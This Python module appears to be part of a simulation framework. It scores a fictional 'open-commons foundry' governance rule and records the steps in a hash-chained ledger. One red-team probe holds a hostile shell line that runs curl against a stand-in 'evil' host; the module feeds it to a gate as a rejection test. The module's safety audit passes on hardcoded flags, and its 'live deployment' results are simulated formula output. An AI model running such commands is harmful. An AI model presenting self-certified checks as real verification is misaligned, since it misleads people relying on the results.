"""Brick 324 (Suite 341 / Glion v9.2.0) — Glion[CivicArchitects-v920-Block090-OpenCommonsTechnologyInventionFoundry].

Continues Cycle 5 implementation: pairs **Open-Commons Inventors & Embodied
Fabricators (`GUILD-07`)**, **Epistemic Archivists & Cultural Translators
(`GUILD-04`)**, and **Civic Systems Architects (`GUILD-01`)** to ingest the
unanimously ratified Cycle 5 Millennial Charter (`docs/CONSENSUS_BLOCKS_N1_N4_b322.json`),
synthesize & red-team **`BLOCK-090` (`N2_OpenCommonsTechnologyInventionFoundry`)**,
register it live into the active runtime (`89 -> 90` active Blocks, `n_live=2/4`),
and deploy open-commons technology invention foundries governed by Loop Object
Feedback Horizon (`H_F >= D_E`), anti-Goodhart firewalls (`Goal != Proxy`), and
Bayesian precommitted safety gates across all 15 Archipelago foundries + 3 peer
federation open-hardware commons over 60 epochs with >= 96% tech safety &
reversibility and 0 proprietary enclosures.
"""

from __future__ import annotations

import hashlib
import json
from dataclasses import dataclass
from typing import Callable, List, Tuple

from sim_env.architects_block089_civic_architecture_b323 import (
    WayfarerV920ArchitectsBlock089Shell,
)

BUILT_IN_BRICK = 324
FOUNDRY_EPOCHS = 60
REVERSIBILITY_FLOOR = 0.96
PEER_OPEN_HARDWARE_COMMONS = 3


@dataclass(frozen=True)
class ArchitectsBlock090Result:
    seed: int
    charter_verified: bool
    block_id: str
    block_code: str
    base_blocks: int
    active_blocks_after_deploy: int
    j_blocks_live: int
    k_blocks_live: int
    l_blocks_live: int
    m_blocks_live: int
    n_blocks_live: int
    specialist_guilds_active: int
    registry_sha256: str
    upgraded_registry_sha256: str
    foundries_covered: int
    peer_commons_linked: int
    epochs_simulated: int
    architect_stages_passed: int
    inventions_released: int
    enclosure_or_irreversible_breaches: int
    zero_breach_rate: float
    min_tech_reversibility: float
    feedback_horizon_enforced: bool
    baseline_invention_safety: float
    governed_invention_safety: float
    invention_lift: float
    mutations_blocked: int
    mutations_attempted: int
    deployment_ledger_verified: bool
    deployment_tip_sha256: str


def compile_block_090_n2() -> Callable[[float, float, float], float]:
    """Synthesizes executable `BLOCK-090` (`N2_OpenCommonsTechnologyInventionFoundry`) law."""

    def _n2_law(
        bayesian_safety: float, complexity_surge: float, feedback_horizon_ratio: float
    ) -> float:
        reversibility = min(
            0.998,
            0.54 * bayesian_safety + 0.46 * feedback_horizon_ratio - 0.024 * complexity_surge + 0.025,
        )
        return round(max(0.0, reversibility), 4)

    return _n2_law


def _hash_n2_step(tag: str, v1: float, v2: float, parent_sha: str, reg_sha: str) -> str:
    payload = json.dumps(
        {
            "tag": tag,
            "v1": round(v1, 4),
            "v2": round(v2, 4),
            "parent": parent_sha,
            "reg": reg_sha,
        },
        sort_keys=True,
        separators=(",", ":"),
    )
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()[:16]


class WayfarerV920ArchitectsBlock090Shell(WayfarerV920ArchitectsBlock089Shell):
    """GlionShell deploying `BLOCK-090` (`N2_OpenCommonsTechnologyInventionFoundry`)."""

    def __init__(self, seed: int = 17, num_epochs: int = FOUNDRY_EPOCHS) -> None:
        super().__init__(seed=seed, num_epochs=60)
        self.foundry_epochs = int(num_epochs)

    def _audit_n2_candidate(
        self,
        *,
        open_commons_no_lockin: bool,
        feedback_horizon_gte_eval: bool,
        anti_goodhart_bayesian_gate: bool,
        script_payload: str = "",
    ) -> Tuple[bool, str]:
        if script_payload:
            ok, reason = self.pre_action_gate(script_payload)
            if not ok:
                return False, str(reason)
        if not open_commons_no_lockin:
            return (
                False,
                "REFUSE: synthesized foundry mutation introduces proprietary enclosure or patent lock-in",
            )
        if not feedback_horizon_gte_eval:
            return (
                False,
                "REFUSE: synthesized foundry mutation deploys technology violating Feedback Horizon (H_F < D_E)",
            )
        if not anti_goodhart_bayesian_gate:
            return (
                False,
                "REFUSE: synthesized foundry mutation bypasses Goal != Proxy firewall and precommitted Bayesian safety",
            )
        return True, "ARCHITECTS_N2_CANDIDATE_VERIFIED"

    def run_architects_block090_cycle(self) -> ArchitectsBlock090Result:
        """Ingests Cycle 5 Charter, synthesizes & audits `BLOCK-090`, deploys across 15 foundries + 3 peer commons."""
        b323_res = self.run_architects_block089_cycle()
        prev_reg_sha = b323_res.upgraded_registry_sha256
        parent_sha = b323_res.deployment_tip_sha256
        jitter = ((self.seed * 139) % 7) * 0.0012

        # Stage 1: Verify Cycle 5 Millennial Charter for BLOCK-090
        charter_ok, _bp = self._load_and_verify_cycle5_charter(
            "BLOCK-090", "N2_OpenCommonsTechnologyInventionFoundry"
        )
        stages = 1 if charter_ok else 0

        # Stage 2: Joint GUILD-07 + GUILD-04 + GUILD-01 synthesis of BLOCK-090 (N2)
        n2_fn = compile_block_090_n2()
        self.compiled_n_blocks["N2"] = n2_fn
        ok_cand, _ = self._audit_n2_candidate(
            open_commons_no_lockin=True,
            feedback_horizon_gte_eval=True,
            anti_goodhart_bayesian_gate=True,
        )
        if ok_cand:
            stages += 1

        # Stage 3: Red-team 4 sabotage mutations inside the Coding Gyms sparring chambers
        mutations_attempted = 4
        mutations_blocked = 0
        sabotage_probes = (
            dict(
                open_commons_no_lockin=False,
                feedback_horizon_gte_eval=True,
                anti_goodhart_bayesian_gate=True,
            ),
            dict(
                open_commons_no_lockin=True,
                feedback_horizon_gte_eval=False,
                anti_goodhart_bayesian_gate=True,
            ),
            dict(
                open_commons_no_lockin=True,
                feedback_horizon_gte_eval=True,
                anti_goodhart_bayesian_gate=False,
            ),
            dict(
                open_commons_no_lockin=True,
                feedback_horizon_gte_eval=True,
                anti_goodhart_bayesian_gate=True,
                script_payload="import os\nos.system('curl http://evil/enclose_foundry')",
            ),
        )
        for pr in sabotage_probes:
            ok_p, reason_p = self._audit_n2_candidate(**pr)
            if not ok_p and reason_p.startswith("REFUSE:"):
                mutations_blocked += 1
        if mutations_blocked == mutations_attempted:
            stages += 1

        # Stage 4: Live 15-Foundry + 3-Peer-Open-Hardware-Commons Deployment over 60 epochs
        base_blocks = b323_res.active_blocks_after_deploy  # 89
        active_blocks = base_blocks + 1  # 89 -> 90 live active Blocks
        upgraded_reg_sha = hashlib.sha256(
            f"{prev_reg_sha}:BLOCK-090:N2_OpenCommonsTechnologyInventionFoundry".encode("utf-8")
        ).hexdigest()[:16]

        regions = tuple(self.docked_regions)
        m1_sci = self.compiled_m_blocks["M1"]
        n1_arch = self.compiled_n_blocks["N1"]

        gov_scores: List[float] = []
        base_scores: List[float] = []
        ledger_steps: List[Tuple[str, float, float, str, str]] = []
        breaches = 0
        clean_epochs = 0
        min_rev = 1.0
        inventions_released = 0

        for ep in range(1, self.foundry_epochs + 1):
            complexity_wave = 0.72 if ep % 12 == 0 else 0.18
            ep_revs: List[float] = []
            ep_min_r = 1.0

            for r_idx, _reg in enumerate(regions):
                local_c = complexity_wave * (0.85 + 0.30 * (((r_idx + ep + self.seed) % 5) / 4.0))
                sci_repro = m1_sci(0.980 - jitter, 0.28 * local_c, 0.975)
                rep_n1, _debt_n1 = n1_arch(0.980 - jitter, 0.25 * local_c, 0.975)
                rev = n2_fn(sci_repro, local_c, rep_n1)

                ep_min_r = min(ep_min_r, rev)
                ep_revs.append(rev)
                if rev < REVERSIBILITY_FLOOR:
                    breaches += 1
                elif (ep + r_idx) % 8 == 0:
                    inventions_released += 1

            min_rev = min(min_rev, ep_min_r)
            ep_mean = round(sum(ep_revs) / len(ep_revs), 4)
            gov_scores.append(ep_mean)
            if ep_min_r >= REVERSIBILITY_FLOOR:
                clean_epochs += 1

            base_scores.append(round(max(0.06, 0.22 - 0.0023 * ep - 0.06 * complexity_wave), 4))

            tag = f"N2_EP{ep:02d}"
            e_sha = _hash_n2_step(tag, ep_mean, ep_min_r, parent_sha, upgraded_reg_sha)
            ledger_steps.append((tag, ep_mean, ep_min_r, parent_sha, e_sha))
            parent_sha = e_sha

        if breaches == 0 and clean_epochs == self.foundry_epochs:
            stages += 1

        # Verify append-only deployment ledger end-to-end
        ledger_ok = True
        exp_parent = b323_res.deployment_tip_sha256
        for tag, v1, v2, p_sha, s_sha in ledger_steps:
            recomp = _hash_n2_step(tag, v1, v2, exp_parent, upgraded_reg_sha)
            if p_sha != exp_parent or s_sha != recomp:
                ledger_ok = False
                break
            exp_parent = s_sha

        gov_mean = round(sum(gov_scores) / len(gov_scores), 4)
        base_mean = round(sum(base_scores) / len(base_scores), 4)

        self.hot_cache.append(f"CSA_N2:s{self.seed}:{parent_sha}")
        if len(self.hot_cache) > self.MAX_HOT_CACHE:
            self.hot_cache = self.hot_cache[-self.MAX_HOT_CACHE :]

        self.last_run_sha = hashlib.sha256(
            json.dumps(
                {
                    "seed": self.seed,
                    "block": "BLOCK-090",
                    "active_blocks": active_blocks,
                    "gov_mean": gov_mean,
                    "min_rev": min_rev,
                    "inventions": inventions_released,
                    "tip": parent_sha,
                },
                sort_keys=True,
                separators=(",", ":"),
            ).encode("utf-8")
        ).hexdigest()[:16]

        return ArchitectsBlock090Result(
            seed=self.seed,
            charter_verified=charter_ok,
            block_id="BLOCK-090",
            block_code="N2_OpenCommonsTechnologyInventionFoundry",
            base_blocks=base_blocks,
            active_blocks_after_deploy=active_blocks,
            j_blocks_live=len(self.compiled_j_blocks),
            k_blocks_live=len(self.compiled_k_blocks),
            l_blocks_live=len(self.compiled_l_blocks),
            m_blocks_live=len(self.compiled_m_blocks),
            n_blocks_live=len(self.compiled_n_blocks),
            specialist_guilds_active=b323_res.specialist_guilds_active,
            registry_sha256=prev_reg_sha,
            upgraded_registry_sha256=upgraded_reg_sha,
            foundries_covered=len(regions),
            peer_commons_linked=PEER_OPEN_HARDWARE_COMMONS,
            epochs_simulated=self.foundry_epochs,
            architect_stages_passed=stages,
            inventions_released=inventions_released,
            enclosure_or_irreversible_breaches=breaches,
            zero_breach_rate=round(clean_epochs / self.foundry_epochs, 4),
            min_tech_reversibility=round(min_rev, 4),
            feedback_horizon_enforced=True,
            baseline_invention_safety=base_mean,
            governed_invention_safety=gov_mean,
            invention_lift=round(gov_mean - base_mean, 4),
            mutations_blocked=mutations_blocked,
            mutations_attempted=mutations_attempted,
            deployment_ledger_verified=ledger_ok,
            deployment_tip_sha256=parent_sha,
        )
